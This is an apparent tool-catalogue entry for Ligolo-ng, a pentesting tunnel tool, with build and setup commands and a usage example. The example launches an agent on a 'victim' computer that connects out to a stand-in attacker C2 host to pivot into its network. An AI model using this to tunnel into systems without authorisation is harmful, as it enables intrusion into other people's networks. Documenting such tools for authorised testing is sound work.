---
name: "ligolo-ng"
url: "https://github.com/nicocha30/ligolo-ng"
tagline: "Tunneling tool that uses a TUN interface"
order: 4
added: 2023-02-03
---

Ligolo-ng is a simple, lightweight and fast tool that allows pentesters to establish tunnels from a reverse TCP/TLS connection using a tun interface (without the need of SOCKS).

Instead of using a SOCKS proxy or TCP/UDP forwarders, Ligolo-ng creates a userland network stack using [Gvisor](https://gvisor.dev/).

When running the relay/proxy server, a tun interface is used, packets sent to this interface are translated, and then transmitted to the agent remote network.

**Install: (Download)** 

Precompiled binaries (Windows/Linux/macOS) are available on the [Release page](https://github.com/nicocha30/ligolo-ng/releases).

**Install: (Build)** 

*Building ligolo-ng (Go >= 1.17 is required):*

```bash
go build -o agent cmd/agent/main.go
go build -o proxy cmd/proxy/main.go

# Build for Windows
GOOS=windows go build -o agent.exe cmd/agent/main.go
GOOS=windows go build -o proxy.exe cmd/proxy/main.go
```

**Setup: (Linux)** 

```bash
sudo ip tuntap add user [your_username] mode tun ligolo
sudo ip link set ligolo up
```

**Setup: (Windows)** 

You need to download the [Wintun](https://www.wintun.net/) driver (used by [WireGuard](https://www.wireguard.com/)) and place the `wintun.dll` in the same folder as Ligolo (make sure you use the right architecture).

**Setup: (Proxy server)** 

```bash
./proxy -h # Help options
./proxy -autocert # Automatically request LetsEncrypt certificates
```

**Usage:**

*Start the agent on your target (victim) computer (no privileges are required!):*

```bash
./agent -connect attacker_c2_server.com:11601
```

A session should appear on the proxy server.

```
INFO[0102] Agent joined. name=nchatelain@nworkstation remote="XX.XX.XX.XX:38000"
```

Use the session command to select the agent.

```
ligolo-ng » session 
? Specify a session : 1 - nchatelain@nworkstation - XX.XX.XX.XX:38000
```

Full usage information can be found [here](https://github.com/nicocha30/ligolo-ng#using-ligolo-ng).

![image](https://user-images.githubusercontent.com/100603074/216729440-80871cad-4c06-4eb5-8e91-d083ea3f1d2b.png)

*Image used from https://github.com/nicocha30/ligolo-ng#demo*
